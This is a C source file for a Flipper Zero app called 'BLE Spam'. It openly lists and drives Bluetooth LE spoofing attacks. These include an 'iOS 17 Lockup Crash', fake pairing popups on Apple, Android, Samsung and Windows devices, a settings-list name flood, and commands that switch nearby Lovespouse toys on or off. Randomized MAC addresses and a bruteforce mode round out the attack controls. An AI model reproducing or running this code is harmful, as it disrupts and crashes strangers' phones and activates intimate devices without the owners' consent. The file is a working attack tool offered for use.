#include <locale/locale_strings.h>
#include "ble_spam.h"
#include <gui/gui.h>
#include <furi_hal_bt.h>
#include <extra_beacon.h>
#include <gui/elements.h>

#include "protocols/_protocols.h"

// Hacked together by @Willy-JL
// Custom adv API by @Willy-JL (idea by @xMasterX)
// iOS 17 Crash by @ECTO-1A
// Android, Samsung and Windows Pairs by @Spooks4576 and @ECTO-1A
// Research on behaviors and parameters by @Willy-JL, @ECTO-1A and @Spooks4576
// Controversy explained at https://willyjl.dev/blog/the-controversy-behind-apple-ble-spam

static Attack attacks[] = {
    {
        .title = L10N_REF(UiTheKitchenSink),
        .text = L10N_REF(UiFloodAllAttacksAtOnce),
        .protocol = NULL,
        .payload =
            {
                .random_mac = true,
                .cfg = {},
            },
    },
    {
        .title = L10N_REF(UiBTSettingsFlood),
        .text = L10N_REF(UiFillsAvailableBTDevices),
        .protocol = &protocol_nameflood,
        .payload =
            {
                .random_mac = true,
                .cfg.nameflood = {},
            },
    },
    {
        .title = L10N_REF(UiIOS17LockupCrash),
        .text = L10N_REF(UiNewerIPhonesLongRange),
        .protocol = &protocol_continuity,
        .payload =
            {
                .random_mac = false,
                .cfg.continuity =
                    {
                        .type = ContinuityTypeCustomCrash,
                    },
            },
    },
    {
        .title = L10N_REF(UiAppleActionModal),
        .text = L10N_REF(UiLockCooldownLongRange),
        .protocol = &protocol_continuity,
        .payload =
            {
                .random_mac = false,
                .cfg.continuity =
                    {
                        .type = ContinuityTypeNearbyAction,
                    },
            },
    },
    {
        .title = L10N_REF(UiAppleDevicePopup),
        .text = L10N_REF(UiNoCooldownCloseRange),
        .protocol = &protocol_continuity,
        .payload =
            {
                .random_mac = false,
                .cfg.continuity =
                    {
                        .type = ContinuityTypeProximityPair,
                    },
            },
    },
    {
        .title = L10N_REF(UiAndroidDeviceConnect),
        .text = L10N_REF(UiRebootCooldownLongRange),
        .protocol = &protocol_fastpair,
        .payload =
            {
                .random_mac = true,
                .cfg.fastpair = {},
            },
    },
    {
        .title = L10N_REF(UiSamsungBudsPopup),
        .text = L10N_REF(UiNoCooldownLongRange),
        .protocol = &protocol_easysetup,
        .payload =
            {
                .random_mac = true,
                .cfg.easysetup =
                    {
                        .type = EasysetupTypeBuds,
                    },
            },
    },
    {
        .title = L10N_REF(UiSamsungWatchPair),
        .text = L10N_REF(UiNoCooldownLongRange),
        .protocol = &protocol_easysetup,
        .payload =
            {
                .random_mac = true,
                .cfg.easysetup =
                    {
                        .type = EasysetupTypeWatch,
                    },
            },
    },
    {
        .title = L10N_REF(UiWindowsDeviceFound),
        .text = L10N_REF(UiNoCooldownShortRange),
        .protocol = &protocol_swiftpair,
        .payload =
            {
                .random_mac = true,
                .cfg.swiftpair = {},
            },
    },
    {
        .title = L10N_REF(UiVibrateEmAll),
        .text = L10N_REF(UiActivateAllLoveSpouseToys),
        .protocol = &protocol_lovespouse,
        .payload =
            {
                .random_mac = true,
                .cfg.lovespouse =
                    {
                        .state = LovespouseStatePlay,
                    },
            },
    },
    {
        .title = L10N_REF(UiDenialOfPleasure),
        .text = L10N_REF(UiDisableAllLoveSpouseToys),
        .protocol = &protocol_lovespouse,
        .payload =
            {
                .random_mac = true,
                .cfg.lovespouse =
                    {
                        .state = LovespouseStateStop,
                    },
            },
    },
};

#define ATTACKS_COUNT ((signed)COUNT_OF(attacks))

static uint16_t delays[] = {20, 50, 100, 200, 500};

typedef struct {
    Ctx ctx;
    View* main_view;
    bool lock_warning;
    uint8_t lock_count;
    FuriTimer* lock_timer;

    bool advertising;
    uint8_t delay;
    GapExtraBeaconConfig config;
    FuriThread* thread;
    int8_t index;
    bool ignore_bruteforce;
} State;

const NotificationSequence solid_message = {
    &message_red_0,
    &message_green_255,
    &message_blue_255,
    &message_do_not_reset,
    &message_delay_10,
    NULL,
};
NotificationMessage blink_message = {
    .type = NotificationMessageTypeLedBlinkStart,
    .data.led_blink.color = LightBlue | LightGreen,
    .data.led_blink.on_time = 10,
    .data.led_blink.period = 100,
};
const NotificationSequence blink_sequence = {
    &blink_message,
    &message_do_not_reset,
    NULL,
};
static void start_blink(State* state) {
    if(!state->ctx.led_indicator) return;
    uint16_t period = delays[state->delay];
    if(period <= 100) period += 30;
    blink_message.data.led_blink.period = period;
    notification_message_block(state->ctx.notification, &blink_sequence);
}
static void stop_blink(State* state) {
    if(!state->ctx.led_indicator) return;
    notification_message_block(state->ctx.notification, &sequence_blink_stop);
}

static void randomize_mac(State* state) {
    furi_hal_random_fill_buf(state->config.address, sizeof(state->config.address));
}

static void start_extra_beacon(State* state) {
    uint8_t size;
    uint8_t* packet;
    uint16_t delay = delays[state->delay];
    GapExtraBeaconConfig* config = &state->config;
    Payload* payload = &attacks[state->index].payload;
    const Protocol* protocol = attacks[state->index].protocol;

    config->min_adv_interval_ms = delay;
    config->max_adv_interval_ms = delay * 1.5;
    if(payload->random_mac) randomize_mac(state);
    furi_check(furi_hal_bt_extra_beacon_set_config(config));

    if(protocol) {
        protocol->make_packet(&size, &packet, payload);
    } else {
        protocols[rand() % protocols_count]->make_packet(&size, &packet, NULL);
    }
    furi_check(furi_hal_bt_extra_beacon_set_data(packet, size));
    free(packet);

    furi_check(furi_hal_bt_extra_beacon_start());
}

static int32_t adv_thread(void* _ctx) {
    State* state = _ctx;
    Payload* payload = &attacks[state->index].payload;
    const Protocol* protocol = attacks[state->index].protocol;
    if(!payload->random_mac) randomize_mac(state);
    start_blink(state);
    if(furi_hal_bt_extra_beacon_is_active()) {
        furi_check(furi_hal_bt_extra_beacon_stop());
    }

    while(state->advertising) {
        if(protocol && payload->mode == PayloadModeBruteforce &&
           payload->bruteforce.counter++ >= 10) {
            payload->bruteforce.counter = 0;
            payload->bruteforce.value =
                (payload->bruteforce.value + 1) % (1 << (payload->bruteforce.size * 8));
        }

        start_extra_beacon(state);

        furi_thread_flags_wait(true, FuriFlagWaitAny, delays[state->delay]);
        furi_check(furi_hal_bt_extra_beacon_stop());
    }

    stop_blink(state);
    return 0;
}

static void toggle_adv(State* state) {
    if(state->advertising) {
        state->advertising = false;
        furi_thread_flags_set(furi_thread_get_id(state->thread), true);
        furi_thread_join(state->thread);
    } else {
        state->advertising = true;
        furi_thread_start(state->thread);
    }
}

#define PAGE_MIN (-5)
#define PAGE_MAX ATTACKS_COUNT
enum {
    PageHelpBruteforce = PAGE_MIN,
    PageHelpApps,
    PageHelpDelay,
    PageHelpDistance,
    PageHelpInfoConfig,
    PageStart = 0,
    PageEnd = ATTACKS_COUNT - 1,
    PageAboutCredits = PAGE_MAX,
};

static void draw_callback(Canvas* canvas, void* _ctx) {
    State* state = *(State**)_ctx;
    LocaleResource back = L10N_REF(UiBack);
    LocaleResource next = L10N_REF(UiNext);
    if(state->index < 0) {
        back = L10N_REF(UiNext);
        next = L10N_REF(UiBack);
    }
    switch(state->index) {
    case PageStart - 1:
        next = L10N_REF(UiSpam);
        break;
    case PageStart:
        back = L10N_REF(UiHelp);
        break;
    case PageEnd:
        next = L10N_REF(UiAbout);
        break;
    case PageEnd + 1:
        back = L10N_REF(UiSpam);
        break;
    }

    const Attack* attack =
        (state->index >= 0 && state->index <= ATTACKS_COUNT - 1) ? &attacks[state->index] : NULL;
    const Payload* payload = attack ? &attack->payload : NULL;
    const Protocol* protocol = attack ? attack->protocol : NULL;

    canvas_set_font(canvas, FontSecondary);
    const Icon* icon = protocol ? protocol->icon : &I_ble_spam;
    canvas_draw_icon(canvas, 4 - (icon == &I_ble_spam), 1, icon);
    elements_draw_fitted_text(canvas, 15, 10, AlignLeft, AlignBottom, 74, L10N(UiBLESpam));

    switch(state->index) {
    case PageHelpBruteforce:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiHelp));
        elements_text_box(
            canvas,
            4,
            13,
            120,
            37,
            AlignLeft,
            AlignTop,
            L10N(UiBruteforceCyclesCodesToFindPopupsHold),
            true);
        break;
    case PageHelpApps:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiHelp));
        elements_text_box(
            canvas,
            4,
            13,
            120,
            37,
            AlignLeft,
            AlignTop,
            L10N(UiSomeAppsInterfereWithTheAttacksStay),
            true);
        break;
    case PageHelpDelay:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiHelp));
        elements_text_box(
            canvas,
            4,
            13,
            120,
            37,
            AlignLeft,
            AlignTop,
            L10N(UiDelayIsTimeBetweenAttackAttemptsTop),
            true);
        break;
    case PageHelpDistance:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiHelp));
        elements_text_box(
            canvas,
            4,
            13,
            120,
            37,
            AlignLeft,
            AlignTop,
            L10N(UiDistanceVariesGreatlySomeAreLongRange),
            true);
        break;
    case PageHelpInfoConfig:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiHelp));
        elements_text_box(
            canvas,
            4,
            13,
            120,
            37,
            AlignLeft,
            AlignTop,
            L10N(UiSeeMoreInfoAndChangeAttackOptions),
            true);
        break;
    case PageAboutCredits:
        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(canvas, 124, 10, AlignRight, AlignBottom, 32, L10N(UiCredits));
        do {
            FuriString* localized_text =
                furi_string_alloc_printf(L10N(UiAppSpamWillyJLMNTMAppleCrashECTO), FAP_VERSION);
            elements_text_box(
                canvas,
                4,
                13,
                120,
                37,
                AlignLeft,
                AlignTop,
                furi_string_get_cstr(localized_text),
                true);
            furi_string_free(localized_text);
        } while(false);
        break;
    default: {
        if(!attack) break;
        if(state->ctx.lock_keyboard && !state->advertising) {
            // Forgive me Lord for I have sinned by handling state in draw
            toggle_adv(state);
        }
        char str[48];

        canvas_set_font(canvas, FontBatteryPercent);
        if(payload->mode == PayloadModeBruteforce) {
            snprintf(
                str,
                sizeof(str),
                "0x%0*lX",
                payload->bruteforce.size * 2,
                payload->bruteforce.value);
        } else {
            snprintf(str, sizeof(str), L10N(UiMs), delays[state->delay]);
        }
        canvas_draw_str_aligned(canvas, 116, 10, AlignRight, AlignBottom, str);
        canvas_draw_icon(canvas, 119, 1, &I_SmallArrowUp_3x5);
        canvas_draw_icon(canvas, 119, 7, &I_SmallArrowDown_3x5);

        if(payload->mode == PayloadModeBruteforce) {
            canvas_set_font(canvas, FontBatteryPercent);
            if(delays[state->delay] < 100) {
                snprintf(str, sizeof(str), L10N(UiMs_0c51800d), delays[state->delay]);
            } else {
                snprintf(str, sizeof(str), "%.1fs>", (double)delays[state->delay] / 1000);
            }
            uint16_t rw = canvas_string_width(canvas, str);
            uint16_t rpill_w = rw + 6;
            uint16_t rpill_x = 125 - rpill_w;
            elements_slightly_rounded_box(canvas, rpill_x, 13, rpill_w, 12);
            canvas_invert_color(canvas);
            canvas_draw_str_aligned(canvas, rpill_x + rpill_w - 3, 22, AlignRight, AlignBottom, str);
            canvas_invert_color(canvas);

            canvas_set_font(canvas, FontSecondary);
            const char* send_label = L10N(UiSend);
            uint16_t lw = canvas_string_width(canvas, send_label);
            uint16_t lpill_w = lw + 6;
            elements_slightly_rounded_box(canvas, 3, 13, lpill_w, 12);
            canvas_invert_color(canvas);
            elements_draw_fitted_text(canvas, 6, 22, AlignLeft, AlignBottom, lw, send_label);
            canvas_invert_color(canvas);

            int32_t mid_left = 3 + lpill_w + 3;
            int32_t mid_w = (int32_t)rpill_x - 3 - mid_left;
            if(mid_w > 6) {
                elements_draw_fitted_text(
                    canvas,
                    mid_left + mid_w / 2,
                    22,
                    AlignCenter,
                    AlignBottom,
                    mid_w,
                    L10N(UiBruteforce));
            }
        } else {
            canvas_set_font(canvas, FontSecondary);
            snprintf(
                str,
                sizeof(str),
                "%02i/%02i: %s",
                state->index + 1,
                ATTACKS_COUNT,
                protocol ? protocol->get_name(payload) : L10N(UiEverythingAND));
            elements_draw_fitted_text(canvas, 4, 22, AlignLeft, AlignBottom, 120, str);
        }

        canvas_set_font(canvas, FontPrimary);
        elements_draw_fitted_text(
            canvas, 4, 35, AlignLeft, AlignBottom, 120, locale_resource_text(attack->title));

        canvas_set_font(canvas, FontSecondary);
        elements_draw_fitted_text(
            canvas, 4, 47, AlignLeft, AlignBottom, 120, locale_resource_text(attack->text));

        elements_button_center(canvas, state->advertising ? L10N(UiStop) : L10N(UiStart));
        break;
    }
    }

    if(state->index > PAGE_MIN) {
        elements_button_left(canvas, locale_resource_text(back));
    }
    if(state->index < PAGE_MAX) {
        elements_button_right(canvas, locale_resource_text(next));
    }

    if(state->lock_warning) {
        canvas_set_font(canvas, FontSecondary);
        elements_bold_rounded_frame(canvas, 14, 8, 99, 48);
        elements_multiline_text_aligned(canvas, 65, 13, AlignLeft, AlignTop, L10N(UiToUnlockPress));
        canvas_draw_icon(canvas, 65, 42, &I_Pin_back_arrow_10x8);
        canvas_draw_icon(canvas, 80, 42, &I_Pin_back_arrow_10x8);
        canvas_draw_icon(canvas, 95, 42, &I_Pin_back_arrow_10x8);
        canvas_draw_icon(canvas, 16, 13, &I_WarningDolphin_45x42);
        canvas_draw_dot(canvas, 17, 61);
    }
}

static bool input_callback(InputEvent* input, void* _ctx) {
    View* view = _ctx;
    State* state = *(State**)view_get_model(view);
    bool consumed = false;

    if(state->ctx.lock_keyboard) {
        consumed = true;
        state->lock_warning = true;
        if(state->lock_count == 0) {
            furi_timer_set_thread_priority(FuriTimerThreadPriorityElevated);
            furi_timer_start(state->lock_timer, 1000);
        }
        if(input->type == InputTypeShort && input->key == InputKeyBack) {
            state->lock_count++;
        }
        if(state->lock_count >= 3) {
            furi_timer_set_thread_priority(FuriTimerThreadPriorityElevated);
            furi_timer_start(state->lock_timer, 1);
        }
    } else if(
        input->type == InputTypeShort || input->type == InputTypeLong ||
        input->type == InputTypeRepeat) {
        consumed = true;

        bool is_attack = state->index >= 0 && state->index <= ATTACKS_COUNT - 1;
        Payload* payload = is_attack ? &attacks[state->index].payload : NULL;
        bool advertising = state->advertising;

        switch(input->key) {
        case InputKeyOk:
            if(is_attack) {
                if(input->type == InputTypeLong) {
                    if(advertising) toggle_adv(state);
                    state->ctx.attack = &attacks[state->index];
                    scene_manager_set_scene_state(state->ctx.scene_manager, SceneConfig, 0);
                    view_commit_model(view, consumed);
                    scene_manager_next_scene(state->ctx.scene_manager, SceneConfig);
                    return consumed;
                } else if(input->type == InputTypeShort) {
                    toggle_adv(state);
                }
            }
            break;
        case InputKeyUp:
            if(is_attack) {
                if(payload->mode == PayloadModeBruteforce) {
                    payload->bruteforce.counter = 0;
                    payload->bruteforce.value =
                        (payload->bruteforce.value + 1) % (1 << (payload->bruteforce.size * 8));
                } else if(state->delay < COUNT_OF(delays) - 1) {
                    state->delay++;
                    if(advertising) start_blink(state);
                }
            }
            break;
        case InputKeyDown:
            if(is_attack) {
                if(payload->mode == PayloadModeBruteforce) {
                    payload->bruteforce.counter = 0;
                    payload->bruteforce.value =
                        (payload->bruteforce.value - 1) % (1 << (payload->bruteforce.size * 8));
                } else if(state->delay > 0) {
                    state->delay--;
                    if(advertising) start_blink(state);
                }
            }
            break;
        case InputKeyLeft:
            if(input->type == InputTypeLong) {
                state->ignore_bruteforce = payload ? (payload->mode != PayloadModeBruteforce) :
                                                     true;
            }
            if(input->type == InputTypeShort || !is_attack || state->ignore_bruteforce ||
               payload->mode != PayloadModeBruteforce) {
                if(state->index > PAGE_MIN) {
                    if(advertising) toggle_adv(state);
                    state->index--;
                }
            } else {
                if(!advertising) {
                    Payload* payload = &attacks[state->index].payload;
                    if(input->type == InputTypeLong && !payload->random_mac) randomize_mac(state);
                    if(furi_hal_bt_extra_beacon_is_active()) {
                        furi_check(furi_hal_bt_extra_beacon_stop());
                    }

                    start_extra_beacon(state);

                    if(state->ctx.led_indicator)
                        notification_message(state->ctx.notification, &solid_message);
                    furi_delay_ms(10);
                    furi_check(furi_hal_bt_extra_beacon_stop());

                    if(state->ctx.led_indicator)
                        notification_message_block(state->ctx.notification, &sequence_reset_rgb);
                }
            }
            break;
        case InputKeyRight:
            if(input->type == InputTypeLong) {
                state->ignore_bruteforce = payload ? (payload->mode != PayloadModeBruteforce) :
                                                     true;
            }
            if(input->type == InputTypeShort || !is_attack || state->ignore_bruteforce ||
               payload->mode != PayloadModeBruteforce) {
                if(state->index < PAGE_MAX) {
                    if(advertising) toggle_adv(state);
                    state->index++;
                }
            } else if(input->type == InputTypeLong) {
                state->delay = (state->delay + 1) % COUNT_OF(delays);
                if(advertising) start_blink(state);
            }
            break;
        case InputKeyBack:
            if(advertising) toggle_adv(state);
            consumed = false;
            break;
        default:
            break;
        }
    }

    view_commit_model(view, consumed);
    return consumed;
}

static void lock_timer_callback(void* _ctx) {
    State* state = _ctx;
    if(state->lock_count < 3) {
        notification_message_block(state->ctx.notification, &sequence_display_backlight_off);
    } else {
        state->ctx.lock_keyboard = false;
    }
    with_view_model(state->main_view, State * *model, { (*model)->lock_warning = false; }, true);
    state->lock_count = 0;
    furi_timer_set_thread_priority(FuriTimerThreadPriorityNormal);
}

static bool custom_event_callback(void* _ctx, uint32_t event) {
    State* state = _ctx;
    return scene_manager_handle_custom_event(state->ctx.scene_manager, event);
}

static void tick_event_callback(void* _ctx) {
    State* state = _ctx;
    bool advertising;
    with_view_model(
        state->main_view, State * *model, { advertising = (*model)->advertising; }, advertising);
    scene_manager_handle_tick_event(state->ctx.scene_manager);
}

static bool back_event_callback(void* _ctx) {
    State* state = _ctx;
    return scene_manager_handle_back_event(state->ctx.scene_manager);
}

int32_t ble_spam(void* p) {
    UNUSED(p);
    GapExtraBeaconConfig prev_cfg;
    const GapExtraBeaconConfig* prev_cfg_ptr = furi_hal_bt_extra_beacon_get_config();
    if(prev_cfg_ptr) {
        memcpy(&prev_cfg, prev_cfg_ptr, sizeof(prev_cfg));
    }
    uint8_t prev_data[EXTRA_BEACON_MAX_DATA_SIZE];
    uint8_t prev_data_len = furi_hal_bt_extra_beacon_get_data(prev_data);
    bool prev_active = furi_hal_bt_extra_beacon_is_active();

    State* state = malloc(sizeof(State));
    state->config.adv_channel_map = GapAdvChannelMapAll;
    state->config.adv_power_level = GapAdvPowerLevel_6dBm;
    state->config.address_type = GapAddressTypePublic;
    state->thread = furi_thread_alloc();
    furi_thread_set_callback(state->thread, adv_thread);
    furi_thread_set_context(state->thread, state);
    furi_thread_set_stack_size(state->thread, 2048);
    state->ctx.led_indicator = true;
    state->lock_timer = furi_timer_alloc(lock_timer_callback, FuriTimerTypeOnce, state);

    state->ctx.notification = furi_record_open(RECORD_NOTIFICATION);
    Gui* gui = furi_record_open(RECORD_GUI);
    state->ctx.view_dispatcher = view_dispatcher_alloc();

    view_dispatcher_set_event_callback_context(state->ctx.view_dispatcher, state);
    view_dispatcher_set_custom_event_callback(state->ctx.view_dispatcher, custom_event_callback);
    view_dispatcher_set_tick_event_callback(state->ctx.view_dispatcher, tick_event_callback, 100);
    view_dispatcher_set_navigation_event_callback(state->ctx.view_dispatcher, back_event_callback);
    state->ctx.scene_manager = scene_manager_alloc(&scene_handlers, &state->ctx);

    state->main_view = view_alloc();
    view_allocate_model(state->main_view, ViewModelTypeLocking, sizeof(State*));
    with_view_model(state->main_view, State * *model, { *model = state; }, false);
    view_set_context(state->main_view, state->main_view);
    view_set_draw_callback(state->main_view, draw_callback);
    view_set_input_callback(state->main_view, input_callback);
    view_dispatcher_add_view(state->ctx.view_dispatcher, ViewMain, state->main_view);

    state->ctx.byte_input = byte_input_alloc();
    view_dispatcher_add_view(
        state->ctx.view_dispatcher, ViewByteInput, byte_input_get_view(state->ctx.byte_input));

    state->ctx.submenu = submenu_alloc();
    view_dispatcher_add_view(
        state->ctx.view_dispatcher, ViewSubmenu, submenu_get_view(state->ctx.submenu));

    state->ctx.text_input = text_input_alloc();
    view_dispatcher_add_view(
        state->ctx.view_dispatcher, ViewTextInput, text_input_get_view(state->ctx.text_input));

    state->ctx.variable_item_list = variable_item_list_alloc();
    view_dispatcher_add_view(
        state->ctx.view_dispatcher,
        ViewVariableItemList,
        variable_item_list_get_view(state->ctx.variable_item_list));

    view_dispatcher_attach_to_gui(state->ctx.view_dispatcher, gui, ViewDispatcherTypeFullscreen);
    scene_manager_next_scene(state->ctx.scene_manager, SceneMain);
    view_dispatcher_run(state->ctx.view_dispatcher);

    view_dispatcher_remove_view(state->ctx.view_dispatcher, ViewByteInput);
    byte_input_free(state->ctx.byte_input);

    view_dispatcher_remove_view(state->ctx.view_dispatcher, ViewSubmenu);
    submenu_free(state->ctx.submenu);

    view_dispatcher_remove_view(state->ctx.view_dispatcher, ViewTextInput);
    text_input_free(state->ctx.text_input);

    view_dispatcher_remove_view(state->ctx.view_dispatcher, ViewVariableItemList);
    variable_item_list_free(state->ctx.variable_item_list);

    view_dispatcher_remove_view(state->ctx.view_dispatcher, ViewMain);
    view_free(state->main_view);

    scene_manager_free(state->ctx.scene_manager);
    view_dispatcher_free(state->ctx.view_dispatcher);
    furi_record_close(RECORD_GUI);
    furi_record_close(RECORD_NOTIFICATION);

    furi_timer_free(state->lock_timer);
    furi_thread_free(state->thread);
    free(state);

    if(furi_hal_bt_extra_beacon_is_active()) {
        furi_check(furi_hal_bt_extra_beacon_stop());
    }
    if(prev_cfg_ptr) {
        furi_check(furi_hal_bt_extra_beacon_set_config(&prev_cfg));
    }
    furi_check(furi_hal_bt_extra_beacon_set_data(prev_data, prev_data_len));
    if(prev_active) {
        furi_check(furi_hal_bt_extra_beacon_start());
    }
    return 0;
}
